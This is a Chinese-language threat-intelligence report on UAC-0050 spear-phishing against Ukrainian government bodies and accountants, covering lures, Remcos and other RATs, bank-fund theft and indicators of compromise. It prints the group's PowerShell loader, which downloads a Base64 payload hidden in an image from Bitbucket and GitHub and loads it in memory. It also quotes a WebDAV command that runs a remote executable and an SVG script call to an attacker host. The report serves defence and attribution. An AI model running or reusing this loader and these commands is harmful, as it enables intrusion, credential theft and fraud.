# [APT] UAC-0050 假冒乌克兰政务司法传票与电信财务催缴邮件诱导运行 Remcos / TEKTONITRMS 盗转资金事件

* **攻击类型**：APT 定向鱼叉邮件钓鱼（双层加密 RAR 压缩包 + 配套访问密码文本 + 双扩展名 `.pdf.lnk` / `.vbs` / `.bat` / `.pif` / WebDAV 远程执行）兼网络间谍、财务网银盗转与心理战（以 `"Fire Cells Group"` 名义散布虚假爆炸威胁）
* **活跃时间与地区**：至少自 **2020 年**起长期活跃于**乌克兰**（目标覆盖政府机构、法院、企业及财务/会计人员）。2023 年 2 月（`CERT-UA#5926` 警报）大规模冒充乌克兰电信 `Ukrtelecom JSC` 投递财务催缴钓鱼邮件；**2024 年 9 月至 10 月**期间累计实施**超过 15 次网络攻击**，并针对接入网银系统的会计终端发起**至少 30 次资金盗转尝试**，单笔盗转金额从**数万至数百万格里夫纳**不等，从终端首次失陷到完成资金盗转耗时最短仅**数小时**（最长数日），赃款多数被兑换为加密货币。
* **涉事软件与样本**：
  * **恶意家族与工具链**：`Remcos`（`REMCOS` RAT，BreakingSecurity 开发的远控软件被恶意滥用）、`TEKTONITRMS`（`Remote Manipulator System` / `rutserv.exe`）、`MEDUZASTEALER`、`LUMMASTEALER`、`XENORAT`、`SECTOPRAT`、`MARSSTEALER`、`DARKTRACKRAT`、`RemoteUtilities`（早期波次）。
  * **CERT-UA 披露核心钓鱼样本与文件名**：
    * 司法/政务诱饵：`Документи (СУД).rar`（`93b777a3bf5c868c9fec5465aa912f79e45589d136cb7e32e74c995ac80c8631`、`17504af5f0b685f934404a49fe6ce392cdaa9717b70099635383d450708d3f89`）、`Копія вихідної позовної ухвали.vbs`（`5640cb7c1399cf63031ade147e623ad9f9d63fb350addc550eae4141c2fe4431`）、`Порядок денний до суду.bat`（`0b6ff11b6bb77a2b5fddd259c021c80096d681e955468e342435ab93d1743cd7`）、`Документи.pdf.lnk`（`acb3954b95e3c897d5ac69a8cc09ed81aace7b3193aa637f5ceb2a4a23204078`）、`Referral.pif`（`d8b7c7178fbadbf169294e4f29dce582f89a5cf372e9da9215aa082330dc12fd`）
    * 财务/银行支付诱饵：`Платіжні документи.zip`（`ef771b151a995a4e3f565f2487ad3a5edc1744dece5858e3f3190da169c37414`）、`Платіжні документи.rar`（`49c4fb1f92aa13d8791f43cfc039c549ad3fad7ebf115373593557dce07624c3`）、`Платіжне доручення.vbs`（`ff1cfb2ff5cec597bd7163ab40e8e33b4729eddd1a76e13b8f759a9b0ff35afc`）、`Копія з позначкою банку.vbs`（`f3d1ba12a5642f65761296e6b5c32c5293864c8413c5fb31d2879b82ac11d298`）
    * 密码说明文本与 PDF：`КОД - 9374094.txt`（`981b325ff7b02abc081c057a1205926209951b6df2d3b6fd73467621403213ed`）、`Gdrive - КОД - 7093309.txt`（`ce165fa419e43e0301900a91db02cbd8946a4e7339207eb4a37a3fca469b3536`）、`Для збереження конфіденційності встановлено автоматичний код доступу до файлу.pdf`（`bf9536e1843762dce2c6fb128944a8cd35201e0ca2ca22ed250c951c243f2d0a`）
    * 落地载荷：`remcos.exe`（`82dd31a160c659f51931971265d5592918cd983ad4d3c8576c48523910a7aa04` 等）、`Xeno RAT.exe`（`18570fe19bfd89075e536d42dea3b8917e8818f2b0536df94c996a70c93a0b94`）、`lumma.exe`（`dda410b4294df67bbc335822b1b633cbb330c652a794224687cd36f1a18c4a55`）、`medusa.exe`（`e7a3f19e416b61a8ecd48993b49d1aae88d9ef5c5cfdc2d7ca7ed184f5e1bb9f`）、`PdfReaderEn.EXE`（`06363ca6381d7c68f453b58f0566966caa9169c25dea626cfcb7001a3dd7bc5f`）
  * **网络 C2 与载荷托管点**：
    * 托管平台与图床载体：`bitbucket[.]org/shieldadas/gsdghjj/downloads/img_test.jpg?11811735`、`bitbucket[.]org/hgdfhdfgd/test/downloads/new_image.jpg?...`、`raw.githubusercontent[.]com/santomalo/audit/main/img_test.jpg?14441723`、`bitbucket[.]org/sdgw/sdge/downloads/*.txt`、`bitbucket[.]org/filedataup/up/downloads/Документи.zip`
    * 恶意域名与 IP：`avoufshire[.]icu`、`qwdfewf[.]com`、`basedsymsotp[.]shop`、`charistmatwio[.]shop`、`commisionipwn[.]shop`、`complainnykso[.]shop`、`faillymoodkywko[.]shop`、`grassemenwji[.]shop`、`ignoracndwko[.]shop`、`preachstrwnwjw[.]shop`、`stitchmiscpaew[.]shop`；IP `77[.]105.161.194`（WebDAV `\\77[.]105.161.194@80\file\6706e721f2c06.exe`）、`101[.]99.93.108`、`101[.]99.93.144`、`101[.]99.94.69`、`111[.]90.147.146`、`111[.]90.147.147`、`111[.]90.148.191`、`157[.]20.182.18`、`172[.]86.68.37`、`185[.]185.71.79`、`213[.]109.202.97`、`45[.]143.166.100`。
  * **关联挂载本地实样**：
    1. `Dokument_05.25_293493.svg`（`UKR-Gov-SVG-SpearPhish`，Web/SVG，SHA-256 `369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55`，`18,247` B，远端回连 `hxxp://gbotupdate19xx[.]com/script[.]php?id=ita@drohobych-rada[.]gov[.]ua`；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/UKR-Gov-SVG-SpearPhish_369da0a0122b_369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.zip` 及 `payloads/UKR-Gov-SVG-SpearPhish_369da0a0122b34aa.svg`）
    2. `Zayava-pro-vyznachennya-obsyagu.chm`（`Ukraine-CHM-SpearPhish`，Windows/CHM，`ITSF` 容器，SHA-256 `9a47db5e7fed418dd1b391ef03c60ec7c990eb1f0777ff72bcd653697a016543`，`441,664` B；本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Ukraine-CHM-SpearPhish_9a47db5e7fed_9a47db5e7fed418dd1b391ef03c60ec7c990eb1f0777ff72bcd653697a016543.zip` 及 `payloads/Ukraine-CHM-SpearPhish_9a47db5e7fed418d.chm`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：冒充电信催缴、司法法院传票与银行付款单据投递钓鱼邮件

* **行为序列与强迫交互**：
  1. **冒充公用事业、法院与银行财会主体**：在 `CERT-UA#5926` 行动中，UAC-0050 大规模冒充乌克兰电信巨头 `Ukrtelecom JSC` 发送催缴函（demand letter）主题钓鱼邮件；在 2024 年 9–10 月波次中，则重点瞄准乌克兰政企单位及使用网银的**财务会计人员**，以“法院诉讼文件”“起诉裁定副本”“法院日程”“支付单据/付款委托书”“银行盖章副本”等紧迫业务名义投递邮件附件。
  2. **嵌套压缩包与访问密码规避网关**：附件常为外层 `.rar` / `.zip` 压缩包（如 `Документи (СУД).rar`、`Платіжні документи.rar`），内部故意采用“双层套娃”结构以绕过邮件网关静态查杀。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 在 `CERT-UA#5926` 行动中，攻击者冒充乌克兰电信公司（`Ukrtelecom JSC`），以“催缴函”（demand letter）为主题向目标发送电子邮件，附件为伪装成财务付款明细的 `.rar` 压缩包。
>
> **【钓鱼附件与诱饵文档原文命名】**
> * 司法法院类：`"Документи (СУД).rar"`（法院文件）、`"Копія вихідної позовної ухвали.vbs"`（起诉裁定书发出副本）、`"Порядок денний до суду.bat"`（法院开庭日程）
> * 财务支付类：`"Платіжні документи.rar"` / `"Платіжні документи.zip"`（付款单据）、`"Платіжне доручення.vbs"`（付款委托书）、`"Копія з позначкою банку.vbs"`（带银行印章的副本）

#### 阶段 2：按“保密访问码”提示手动解压加密压缩包并运行伪装单据

* **行为序列与强迫交互**：
  1. **读取配套“访问密码”提示文件**：受害者打开外层压缩包后，会看到一个写有个人访问码（personal access code）的文本文件或 PDF 提示文件（如 `КОД - 9374094.txt`、`Gdrive - КОД - 7093309.txt`、`Для збереження конфіденційності встановлено автоматичний код доступу до файлу.pdf`），以及第二个受密码保护的 `.rar` 压缩包。
  2. **输入密码解压并双击可执行载体**：受害者按照“为保护机密已自动设置文件访问码”的提示手动输入密码解压内层压缩包，随后双击伪装为官方文件或 PDF 阅读器的载荷（如 `.exe`、`.vbs`、`.bat`、`.pif` 或双扩展名 `.pdf.lnk`）。
  3. **多载体衍生投递（关联本地实样）**：在 2025 年 8 月定向乌克兰市政机关的关联波次中，攻击者改用 `.svg` 文件 `Dokument_05.25_293493.svg`，在浏览器中呈现公文加载假进度条（10% 递进至 100%）稳住目标并回连远端 PHP 脚本；2026 年 10 月关联样本中则采用 `.chm` 编译帮助文件 `Zayava-pro-vyznachennya-obsyagu.chm` 封装投递。
* **真实诱骗原话 / 界面文案**：

> **【加密文档访问码提示文件原名】**
> * `"Для збереження конфіденційності встановлено автоматичний код доступу до файлу.pdf"`（为保护机密性，已为文件设置自动访问密码）
> * `"КОД - 9374094.txt"` / `"Gdrive - КОД - 7093309.txt"`（密码提示文本）

#### 阶段 3：图床隐写加载、PowerShell 无文件反射执行与远控持久化

* **行为序列与强迫交互**：
  1. **从 Bitbucket / GitHub 下载伪装 JPG 的 Base64 载荷**：初始脚本运行后启动隐藏窗口 `powershell.exe -windowstyle hidden -executionpolicy bypass`，随机从 `bitbucket[.]org/shieldadas/gsdghjj/downloads/img_test.jpg?...` 或 `raw.githubusercontent[.]com/santomalo/audit/main/img_test.jpg?...` 拉取图片字节流，在文本中定位 `<<BASE64_START>>` 与 `<<BASE64_END>>` 标记，解码并通过 `[System.Reflection.Assembly]::Load` 在内存中加载 .NET 程序集 `testpowershell.Home` 并调用方法 `la` 注入 `RegAsm` / `svhost`。
  2. **WebDAV 共享路径补充执行**：部分波次直接通过 `powershell.exe -c "explorer '\\77[.]105.161.194@80\file\'"; Start-Sleep -Seconds 1; Stop-Process -Name explorer; \\77[.]105.161.194@80\file\6706e721f2c06.exe` 从远程 WebDAV 挂载执行载荷。
  3. **植入多款商业与开源远控后门并建立自启动**：最终落地 `REMCOS`（写注册表 `HKCU\SOFTWARE\goosddfvv-L97IFZ`）、`TEKTONITRMS`（落盘 `%APPDATA%\RMS Agent\70270\5011615F40\rutserv.exe` 与 `settings.dat`，并在 `HKCU\SOFTWARE\TektonIT\...` 写入回调配置），以及 `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\InnoCraft.url`、`HKCU\...\Run\'My Program'` 等持久化项。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（该阶段在隐藏 PowerShell 与后台进程中执行）。

#### 阶段 4：间谍窃密、财务网银数小时极速盗转与心理战协同

* **行为序列与强迫交互**：
  1. **凭据窃密与远程桌面接管**：攻击者同时利用 `MEDUZASTEALER`、`LUMMASTEALER`、`MARSSTEALER` 及 `REMCOS` / `TEKTONITRMS` / `XENORAT` 对失陷政府与企业主机实施屏幕监控、键盘记录与凭据窃取。
  2. **篡改或伪造网银付款指令盗转资金**：一旦侵入财务或会计人员电脑，UAC-0050 通过远控工具直接操作其远程银行服务系统（Remote Banking），伪造或篡改付款单据将企业或个体工商户账户资金转出（单笔数万至数百万格里夫纳）；最快可在主机失陷后**数小时内**完成资金盗转并迅速兑换为加密货币洗白，从而为其采购商业恶意软件许可证提供资金闭环。
  3. **“Fire Cells Group”信息心理战（IPSO）**：CERT-UA 证实 UAC-0050 同步以 `"Fire Cells Group"` 品牌名义向社会广泛散布虚假建筑爆炸物威胁（мінування будівель）、买凶杀人或物理破坏财产恐吓信息，实现“网络间谍 + 金融犯罪 + 心理战”三位一体作业。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 信息心理战阶段，UAC-0050 以 `"Fire Cells Group"` 品牌名义向外散布关于建筑物被埋设爆炸物、买凶暗杀或实施物理财产破坏的虚假恐吓通告。

---

### 真实样本静态逆向与代码对抗特征

#### 1. CERT-UA 披露的图床隐写 PowerShell 反射加载代码（核心片段）

```powershell
powershell.exe -windowstyle hidden -executionpolicy bypass -Noprofile -command [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
function DownloadDataFromLinks {
    param ([string[]]$links)
    $webClient = New-Object System.Net.WebClient;
    $shuffledLinks = Get-Random -InputObject $links -Count $links.Length;
    foreach ($link in $shuffledLinks) {
        try { return $webClient.DownloadData($link) } catch { continue }
    };
    return $null
};
$links = @('hXXps://bitbucket[.]org/shieldadas/gsdghjj/downloads/img_test.jpg?11811735', 'hXXps://raw.githubusercontent[.]com/santomalo/audit/main/img_test.jpg?14441723');
$imageBytes = DownloadDataFromLinks $links;
if ($imageBytes -ne $null) {
    $imageText = [System.Text.Encoding]::UTF8.GetString($imageBytes);
    $startFlag = '<<BASE64_START>>'; $endFlag = '<<BASE64_END>>';
    $startIndex = $imageText.IndexOf($startFlag); $endIndex = $imageText.IndexOf($endFlag);
    if ($startIndex -ge 0 -and $endIndex -gt $startIndex) {
        $startIndex += $startFlag.Length;
        $base64Command = $imageText.Substring($startIndex, $endIndex - $startIndex);
        $commandBytes = [System.Convert]::FromBase64String($base64Command);
        $loadedAssembly = [System.Reflection.Assembly]::Load($commandBytes);
        $type = $loadedAssembly.GetType('testpowershell.Home');
        $method = $type.GetMethod('la').Invoke($null, [object[]] ('txt.asudem/sdaolnwod/egds/wgds/gro.tekcubtib//:sptth', '0', 'svhost', 'RegAsm', '0'))
    }
}
```
* 另有变体将上述脚本进一步转为 Unicode Base64 并将字符 `A` 替换为 `#`（`$codigo.replace('#','A')`）以逃避命令行关键字审计；逆序字符串 `'txt.asudem/sdaolnwod/egds/wgds/gro.tekcubtib//:sptth'` 解码后指向 `https://bitbucket.org/sdgw/sdge/downloads/medusa.txt`（或 `one.txt`）。

#### 2. 关联本地实样静态特征核验

1. **乌克兰市政定向 SVG 鱼叉实样（`Dokument_05.25_293493.svg`，`369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55`，`18,247` B）**：
   * 实测在 `<foreignObject>` 内嵌 XHTML 结构，顶部直接加载携带目标市政部门官方邮箱标识的远端脚本：`<script src='hxxp://gbotupdate19xx[.]com/script[.]php?id=ita@drohobych-rada[.]gov[.]ua'>`（精准锁定利沃夫州德罗霍贝奇市政府 IT 邮箱）。
   * 脚本尾部通过 `100ms` 定时器步进递增进度条宽度至 `100%`，并在 `#loaded` 与 `#wait` 元素间切换显示，制造官方文档正在加载的界面假象；整份样本无任何密码输入框结构，定位于投递阶段诱饵。
2. **乌克兰语编译帮助文档 CHM 实样（`Zayava-pro-vyznachennya-obsyagu.chm`，`9a47db5e7fed418dd1b391ef03c60ec7c990eb1f0777ff72bcd653697a016543`，`441,664` B）**：
   * 实测文件头魔数为标准 `ITSF`（`49 54 53 46`），体积 `441,664` 字节；文件以乌克兰语“关于确定范围的声明”命名投递，内部采用 LZX 压缩流封装。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [CERT-UA: UAC-0050 Triad: Cyberespionage, Financial Crimes, and Information-Psychological Operations](https://cert.gov.ua/article/6281009)
  * [SOC Prime (citing CERT-UA): UAC-0050 Group Targets Ukrainian Government Entities Using Remcos](https://socprime.com/blog/remcos-malware-detection-uac-0050-group-targets-ukrainian-government-entities-in-phishing-attacks-using-remote-access-software)
* **真实下载样本**：
  * `UKR-Gov-SVG-SpearPhish`（`Dokument_05.25_293493.svg`）：MalwareBazaar 归档 SHA-256 [`369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55`](https://bazaar.abuse.ch/sample/369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55/)（本地归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/UKR-Gov-SVG-SpearPhish_369da0a0122b_369da0a0122b34aa3334092e1a2d19ec679e579dede7712d51c0ee699e382f55.zip`；本地解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/UKR-Gov-SVG-SpearPhish_369da0a0122b34aa.svg`）
  * `Ukraine-CHM-SpearPhish`（`Zayava-pro-vyznachennya-obsyagu.chm`）：MalwareBazaar 归档 SHA-256 [`9a47db5e7fed418dd1b391ef03c60ec7c990eb1f0777ff72bcd653697a016543`](https://bazaar.abuse.ch/sample/9a47db5e7fed418dd1b391ef03c60ec7c990eb1f0777ff72bcd653697a016543/)（本地归档：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/Ukraine-CHM-SpearPhish_9a47db5e7fed_9a47db5e7fed418dd1b391ef03c60ec7c990eb1f0777ff72bcd653697a016543.zip`；本地解包实样：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/Ukraine-CHM-SpearPhish_9a47db5e7fed418d.chm`）
